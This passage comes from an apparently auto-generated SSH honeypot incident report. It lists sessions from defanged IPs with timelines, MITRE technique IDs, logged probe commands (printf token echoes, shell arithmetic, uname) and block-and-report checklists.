| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d46d6bcd092938fb2e98f867cf2d67d2_small_control'"'"' '"'"'check_d46d6bcd092938fb2e98f867cf2d67d2'"'"'', printf '\n%s|%s\n' 'check_d46d6bcd092938fb2e98f867cf2d67d2_small_control' 'check_d46d6bcd092938fb2e98f867cf2d67d2', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_d46d6bcd092938fb2e98f867cf2d67d2_small_math'"'"' "$((544*841+62))"', (544*841+62, printf '\n%s|%s\n' 'check_d46d6bcd092938fb2e98f867cf2d67d2_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 02:59:30` | `cowrie.session.connect` |
| `2026-12-16 02:59:31` | `cowrie.client.version` |
| `2026-12-16 02:59:31` | `cowrie.client.kex` |
| `2026-12-16 02:59:34` | `cowrie.login.success` |
| `2026-12-16 02:59:36` | `cowrie.client.size` |
| `2026-12-16 02:59:37` | `cowrie.session.params` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| `2026-12-16 02:59:38` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-4441a77334d7

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 03:01 |
| **Last Seen** | 2026-12-16 03:02 |
| **Session Duration** | 13s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_0f20d5e62329971a6785413a0121228f_small_control'"'"' '"'"'check_0f20d5e62329971a6785413a0121228f'"'"'', printf '\n%s|%s\n' 'check_0f20d5e62329971a6785413a0121228f_small_control' 'check_0f20d5e62329971a6785413a0121228f', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_0f20d5e62329971a6785413a0121228f_small_math'"'"' "$((882*254+90))"', (882*254+90, printf '\n%s|%s\n' 'check_0f20d5e62329971a6785413a0121228f_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:01:50` | `cowrie.session.connect` |
| `2026-12-16 03:01:51` | `cowrie.client.version` |
| `2026-12-16 03:01:51` | `cowrie.client.kex` |
| `2026-12-16 03:01:54` | `cowrie.login.success` |
| `2026-12-16 03:01:57` | `cowrie.client.size` |
| `2026-12-16 03:01:57` | `cowrie.session.params` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| `2026-12-16 03:01:58` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-7c0ae4bc5d2c

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 03:04 |
| **Last Seen** | 2026-12-16 03:04 |
| **Session Duration** | 12s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_8c3af6cffdc1aaaa236ccf43d46beafd_small_control'"'"' '"'"'check_8c3af6cffdc1aaaa236ccf43d46beafd'"'"'', printf '\n%s|%s\n' 'check_8c3af6cffdc1aaaa236ccf43d46beafd_small_control' 'check_8c3af6cffdc1aaaa236ccf43d46beafd', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_8c3af6cffdc1aaaa236ccf43d46beafd_small_math'"'"' "$((7*751+9))"', (7*751+9, printf '\n%s|%s\n' 'check_8c3af6cffdc1aaaa236ccf43d46beafd_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:04:07` | `cowrie.session.connect` |
| `2026-12-16 03:04:08` | `cowrie.client.version` |
| `2026-12-16 03:04:08` | `cowrie.client.kex` |
| `2026-12-16 03:04:11` | `cowrie.login.success` |
| `2026-12-16 03:04:14` | `cowrie.client.size` |
| `2026-12-16 03:04:15` | `cowrie.session.params` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| `2026-12-16 03:04:15` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-da392cdcd006

| Field | Detail |
|---|---|
| **Source IP** | `77.239.124[.]246` |
| **First Seen** | 2026-12-16 03:05 |
| **Last Seen** | 2026-12-16 03:05 |
| **Session Duration** | 3s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `uname -s -v -n -r -m` |
| **TTPs (MITRE)** | T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:05:31` | `cowrie.session.connect` |
| `2026-12-16 03:05:31` | `cowrie.client.version` |
| `2026-12-16 03:05:31` | `cowrie.client.kex` |
| `2026-12-16 03:05:33` | `cowrie.login.success` |
| `2026-12-16 03:05:34` | `cowrie.session.params` |
| `2026-12-16 03:05:34` | `cowrie.command.input` |
| `2026-12-16 03:05:35` | `cowrie.log.closed` |
| `2026-12-16 03:05:35` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `77.239.124[.]246` to AbuseIPDB if not already reported
- [ ] Block `77.239.124[.]246` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1004fa26785f

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 03:06 |
| **Last Seen** | 2026-12-16 03:06 |
| **Session Duration** | 14s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_fe6c7fce273fbcce17309ef0508014e7_small_control'"'"' '"'"'check_fe6c7fce273fbcce17309ef0508014e7'"'"'', printf '\n%s|%s\n' 'check_fe6c7fce273fbcce17309ef0508014e7_small_control' 'check_fe6c7fce273fbcce17309ef0508014e7', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_fe6c7fce273fbcce17309ef0508014e7_small_math'"'"' "$((328*16+46))"', (328*16+46, printf '\n%s|%s\n' 'check_fe6c7fce273fbcce17309ef0508014e7_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:06:22` | `cowrie.session.connect` |
| `2026-12-16 03:06:23` | `cowrie.client.version` |
| `2026-12-16 03:06:23` | `cowrie.client.kex` |
| `2026-12-16 03:06:26` | `cowrie.login.success` |
| `2026-12-16 03:06:29` | `cowrie.client.size` |
| `2026-12-16 03:06:29` | `cowrie.session.params` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| `2026-12-16 03:06:31` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-3c9f14c79793

| Field | Detail |
|---|---|
| **Source IP** | `64.205.72[.]21` |
| **First Seen** | 2026-12-16 03:07 |
| **Last Seen** | 2026-12-16 03:07 |
| **Session Duration** | 0s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `User-Agent: Mozilla/5.0 (compatible; Infrawatch/1.0; +hxxps://infrawat.ch/), Accept: */*, Connection: close` |
| **TTPs (MITRE)** | T1078 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:07:55` | `cowrie.session.connect` |
| `2026-12-16 03:07:55` | `cowrie.login.success` |
| `2026-12-16 03:07:56` | `cowrie.session.params` |
| `2026-12-16 03:07:56` | `cowrie.command.input` |
| `2026-12-16 03:07:56` | `cowrie.command.input` |
| `2026-12-16 03:07:56` | `cowrie.command.failed` |
| `2026-12-16 03:07:56` | `cowrie.command.input` |
| `2026-12-16 03:07:56` | `cowrie.command.failed` |
| `2026-12-16 03:07:56` | `cowrie.command.input` |
| `2026-12-16 03:07:56` | `cowrie.log.closed` |
| `2026-12-16 03:07:56` | `cowrie.session.closed` |

**Recommended Actions:**
- [ ] Submit `64.205.72[.]21` to AbuseIPDB if not already reported
- [ ] Block `64.205.72[.]21` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-1681409a7e81

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 03:10 |
| **Last Seen** | 2026-12-16 03:11 |
| **Session Duration** | 12s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_21e32707ebb9bd54e2fe71a4f47e6e1c_small_control'"'"' '"'"'check_21e32707ebb9bd54e2fe71a4f47e6e1c'"'"'', printf '\n%s|%s\n' 'check_21e32707ebb9bd54e2fe71a4f47e6e1c_small_control' 'check_21e32707ebb9bd54e2fe71a4f47e6e1c', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_21e32707ebb9bd54e2fe71a4f47e6e1c_small_math'"'"' "$((700*82+43))"', (700*82+43, printf '\n%s|%s\n' 'check_21e32707ebb9bd54e2fe71a4f47e6e1c_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:10:51` | `cowrie.session.connect` |
| `2026-12-16 03:10:52` | `cowrie.client.version` |
| `2026-12-16 03:10:52` | `cowrie.client.kex` |
| `2026-12-16 03:10:56` | `cowrie.login.success` |
| `2026-12-16 03:10:59` | `cowrie.client.size` |
| `2026-12-16 03:11:00` | `cowrie.session.params` |
| `2026-12-16 03:11:00` | `cowrie.command.input` |
| `2026-12-16 03:11:00` | `cowrie.command.input` |
| `2026-12-16 03:11:01` | `cowrie.command.input` |
| `2026-12-16 03:11:01` | `cowrie.command.input` |
| `2026-12-16 03:11:01` | `cowrie.command.input` |
| `2026-12-16 03:11:01` | `cowrie.command.input` |
| `2026-12-16 03:11:01` | `cowrie.command.input` |
| `2026-12-16 03:11:01` | `cowrie.command.input` |
| `2026-12-16 03:11:01` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-402125aa284d

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 03:13 |
| **Last Seen** | 2026-12-16 03:13 |
| **Session Duration** | 11s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e19863e0d18fc48cf2a954c67aba9159_small_control'"'"' '"'"'check_e19863e0d18fc48cf2a954c67aba9159'"'"'', printf '\n%s|%s\n' 'check_e19863e0d18fc48cf2a954c67aba9159_small_control' 'check_e19863e0d18fc48cf2a954c67aba9159', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_e19863e0d18fc48cf2a954c67aba9159_small_math'"'"' "$((924*794+38))"', (924*794+38, printf '\n%s|%s\n' 'check_e19863e0d18fc48cf2a954c67aba9159_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:13:08` | `cowrie.session.connect` |
| `2026-12-16 03:13:09` | `cowrie.client.version` |
| `2026-12-16 03:13:09` | `cowrie.client.kex` |
| `2026-12-16 03:13:13` | `cowrie.login.success` |
| `2026-12-16 03:13:15` | `cowrie.client.size` |
| `2026-12-16 03:13:16` | `cowrie.session.params` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| `2026-12-16 03:13:17` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-def381608995

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 03:15 |
| **Last Seen** | 2026-12-16 03:15 |
| **Session Duration** | 13s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c225781531c7bc0231ee84a701238bef_small_control'"'"' '"'"'check_c225781531c7bc0231ee84a701238bef'"'"'', printf '\n%s|%s\n' 'check_c225781531c7bc0231ee84a701238bef_small_control' 'check_c225781531c7bc0231ee84a701238bef', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_c225781531c7bc0231ee84a701238bef_small_math'"'"' "$((849*21+38))"', (849*21+38, printf '\n%s|%s\n' 'check_c225781531c7bc0231ee84a701238bef_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:15:29` | `cowrie.session.connect` |
| `2026-12-16 03:15:29` | `cowrie.client.version` |
| `2026-12-16 03:15:29` | `cowrie.client.kex` |
| `2026-12-16 03:15:34` | `cowrie.login.success` |
| `2026-12-16 03:15:36` | `cowrie.client.size` |
| `2026-12-16 03:15:37` | `cowrie.session.params` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| `2026-12-16 03:15:38` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### 🔴 HIGH · IR-76e0bbb64748

| Field | Detail |
|---|---|
| **Source IP** | `80.94.92[.]179` |
| **First Seen** | 2026-12-16 03:17 |
| **Last Seen** | 2026-12-16 03:18 |
| **Session Duration** | 13s |
| **Login Attempts** | 1 |
| **Auth Success** | ✅ Yes — session established |
| **Commands Executed** | `sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_11594361b67fe5c7e05ac1bd1e0a97c8_small_control'"'"' '"'"'check_11594361b67fe5c7e05ac1bd1e0a97c8'"'"'', printf '\n%s|%s\n' 'check_11594361b67fe5c7e05ac1bd1e0a97c8_small_control' 'check_11594361b67fe5c7e05ac1bd1e0a97c8', sh -c 'printf '"'"'\n%s|%s\n'"'"' '"'"'check_11594361b67fe5c7e05ac1bd1e0a97c8_small_math'"'"' "$((454*403+77))"', (454*403+77, printf '\n%s|%s\n' 'check_11594361b67fe5c7e05ac1bd1e0a97c8_small_math' ")"` |
| **TTPs (MITRE)** | T1059.004 · T1078 · T1592 |

**Attack Timeline:**

| Time (UTC) | Event |
|---|---|
| `2026-12-16 03:17:51` | `cowrie.session.connect` |
| `2026-12-16 03:17:52` | `cowrie.client.version` |
| `2026-12-16 03:17:52` | `cowrie.client.kex` |
| `2026-12-16 03:17:56` | `cowrie.login.success` |
| `2026-12-16 03:17:59` | `cowrie.client.size` |
| `2026-12-16 03:18:00` | `cowrie.session.params` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| `2026-12-16 03:18:01` | `cowrie.command.input` |
| … | _47 more event(s) — see ir_cases.json_ |

**Recommended Actions:**
- [ ] Submit `80.94.92[.]179` to AbuseIPDB if not already reported
- [ ] Block `80.94.92[.]179` at perimeter firewall / security group
- [ ] Review commands for lateral movement indicators
- [ ] Escalate to Tier 2 if pattern repeats next shift

### Additional priority cases (60) — compact view

| Case | Severity | Source IP | First Seen | Auth | Cmds | DL | TTPs |
|---|---|---|---|---|---|---|---|
| IR-14fcd3031b78 | HIGH | `80.94.92[.]179` | 2026-12-16 03:20 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b6d70265bd40 | HIGH | `80.94.92[.]179` | 2026-12-16 03:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0a57de7f2c43 | HIGH | `80.94.92[.]179` | 2026-12-16 03:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-aeda8ee5a1c2 | HIGH | `80.94.92[.]179` | 2026-12-16 03:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d77b37a095db | HIGH | `80.94.92[.]179` | 2026-12-16 03:29 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-d83448f7f3f2 | HIGH | `69.181.53[.]193` | 2026-12-16 03:30 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-c707b0606226 | HIGH | `80.94.92[.]179` | 2026-12-16 03:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2d4c33d2d605 | HIGH | `80.94.92[.]179` | 2026-12-16 03:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-93892015e7df | HIGH | `80.94.92[.]179` | 2026-12-16 03:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-0e516f150880 | HIGH | `80.94.92[.]179` | 2026-12-16 03:38 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-727cf57f79ca | HIGH | `80.94.92[.]179` | 2026-12-16 03:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-af31a1215ec0 | HIGH | `80.94.92[.]179` | 2026-12-16 03:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7bf3168a97c7 | HIGH | `80.94.92[.]179` | 2026-12-16 03:45 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-afc9e84c1d32 | HIGH | `80.94.92[.]179` | 2026-12-16 03:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2f30dbb8112e | HIGH | `193.24.211[.]213` | 2026-12-16 03:49 | Y | 0 | 0 | `T1078 · T1592` |
| IR-8369a296dc75 | HIGH | `80.94.92[.]179` | 2026-12-16 03:50 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5442b18581af | HIGH | `103.44.14[.]24` | 2026-12-16 03:53 | Y | 16 | 1 | `T1021.004 · T1078 · T1083` |
| IR-ee6e2643aeea | HIGH | `195.178.110[.]217` | 2026-12-16 03:56 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-bb0c7e375382 | HIGH | `195.178.110[.]217` | 2026-12-16 03:57 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f01e8786968f | HIGH | `195.178.110[.]217` | 2026-12-16 03:59 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3eb698c713ad | HIGH | `77.239.124[.]246` | 2026-12-16 04:00 | Y | 1 | 0 | `T1078 · T1592` |
| IR-34deca03a655 | HIGH | `195.178.110[.]217` | 2026-12-16 04:00 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b448493d6d60 | HIGH | `195.178.110[.]217` | 2026-12-16 04:01 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f5e23854f2e9 | HIGH | `103.248.120[.]6` | 2026-12-16 04:02 | Y | 2 | 1 | `T1021.004 · T1078 · T1105` |
| IR-3dc3f5b917a7 | HIGH | `103.248.120[.]6` | 2026-12-16 04:02 | Y | 0 | 0 | `T1078 · T1592` |
| IR-508f3a43a624 | HIGH | `195.178.110[.]217` | 2026-12-16 04:04 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8f5f90edc4b0 | HIGH | `195.178.110[.]217` | 2026-12-16 04:06 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-664c4fa2c4ce | HIGH | `195.178.110[.]217` | 2026-12-16 04:07 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b83375125bcb | HIGH | `195.178.110[.]217` | 2026-12-16 04:08 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9252c92ed441 | HIGH | `195.178.110[.]217` | 2026-12-16 04:10 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-804f6a7932fd | HIGH | `195.178.110[.]217` | 2026-12-16 04:11 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-6e6bd5e03bfc | HIGH | `195.178.110[.]217` | 2026-12-16 04:12 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c8ed151b7ed0 | HIGH | `195.178.110[.]217` | 2026-12-16 04:14 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-7d2cfb4357ec | HIGH | `195.178.110[.]217` | 2026-12-16 04:15 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8ca263d912bf | HIGH | `195.178.110[.]217` | 2026-12-16 04:16 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-c5c152ce6478 | HIGH | `195.178.110[.]217` | 2026-12-16 04:18 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-385699ff7982 | HIGH | `195.178.110[.]217` | 2026-12-16 04:19 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-fdcdb5bca18d | HIGH | `195.178.110[.]217` | 2026-12-16 04:21 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b1b63b7dca14 | HIGH | `35.210.135[.]215` | 2026-12-16 04:22 | Y | 0 | 0 | `T1078 · T1592` |
| IR-7cab6459f796 | HIGH | `195.178.110[.]217` | 2026-12-16 04:22 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3773839b38a1 | HIGH | `195.178.110[.]217` | 2026-12-16 04:24 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-1bb753ba7d2c | HIGH | `35.206.186[.]134` | 2026-12-16 04:25 | Y | 0 | 0 | `T1078 · T1592` |
| IR-979bb4df535b | HIGH | `195.178.110[.]217` | 2026-12-16 04:27 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-71475d35511c | HIGH | `195.178.110[.]217` | 2026-12-16 04:28 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ba3843ae298d | HIGH | `195.178.110[.]217` | 2026-12-16 04:30 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2610e1649655 | HIGH | `195.178.110[.]217` | 2026-12-16 04:31 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-b38805925a0e | HIGH | `195.178.110[.]217` | 2026-12-16 04:33 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5825645716d9 | HIGH | `195.178.110[.]217` | 2026-12-16 04:34 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2dfb3ccd4690 | HIGH | `195.178.110[.]217` | 2026-12-16 04:36 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-2465dc61d212 | HIGH | `195.178.110[.]217` | 2026-12-16 04:37 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-9e5c0c6b490c | HIGH | `195.178.110[.]217` | 2026-12-16 04:39 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-ef0a864ed580 | HIGH | `195.178.110[.]217` | 2026-12-16 04:40 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8fabeb311968 | HIGH | `195.178.110[.]217` | 2026-12-16 04:42 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-f09b0d4e3c54 | HIGH | `195.178.110[.]217` | 2026-12-16 04:43 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-e0e1b0cf6c00 | HIGH | `195.178.110[.]217` | 2026-12-16 04:44 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-3b9fdfc6cac4 | HIGH | `45.79.115[.]134` | 2026-12-16 04:45 | Y | 3 | 0 | `T1078` |
| IR-fe391e7be9b6 | HIGH | `195.178.110[.]217` | 2026-12-16 04:46 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-167467d93eea | HIGH | `195.178.110[.]217` | 2026-12-16 04:47 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-8126e4855008 | HIGH | `195.178.110[.]217` | 2026-12-16 04:48 | Y | 42 | 0 | `T1059.004 · T1078 · T1592` |
| IR-5788b81fd36e | MEDIUM | `77.239.124[.]216` | 2026-12-16 01:44 | N | 1 | 0 | `` |

---

## 📡 Reconnaissance Activity — Grouped by Source IP

> Repeated connect/close sessions with no auth success, commands, or downloads.
> Grouped within a 120-minute window per IP to reduce noise.

| IP | Sessions | First Seen | Last Seen | Duration | Login Attempts | TTPs | Severity |
|---|---|---|---|---|---|---|---|
| `186.195.16[.]41` | **3** | 2026-12-16 01:49 | 2026-12-16 04:01 | 5m | 0 | `T1592` | 🟢 LOW |
| `18.116.101[.]220` | **2** | 2026-12-16 03:18 | 2026-12-16 04:16 | 0m | 0 | `T1592` | 🟢 LOW |
| `193.47.62[.]148` | **2** | 2026-12-16 01:59 | 2026-12-16 02:47 | 0m | 0 | `T1592` | 🟢 LOW |
| `195.178.110[.]217` | **2** | 2026-12-16 03:53 | 2026-12-16 04:03 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `77.239.124[.]246` | **2** | 2026-12-16 03:04 | 2026-12-16 04:14 | 0m | 1 | `T1110.001 · T1592` | 🟢 LOW |
| `101.66.165[.]103` | 1 | 2026-12-16 02:30 | 2026-12-16 02:30 | 0s | 0 | `T1592` | 🟢 LOW |
| `118.194.250[.]31` | 1 | 2026-12-16 04:13 | 2026-12-16 04:13 | 0s | 0 | `T1592` | 🟢 LOW |
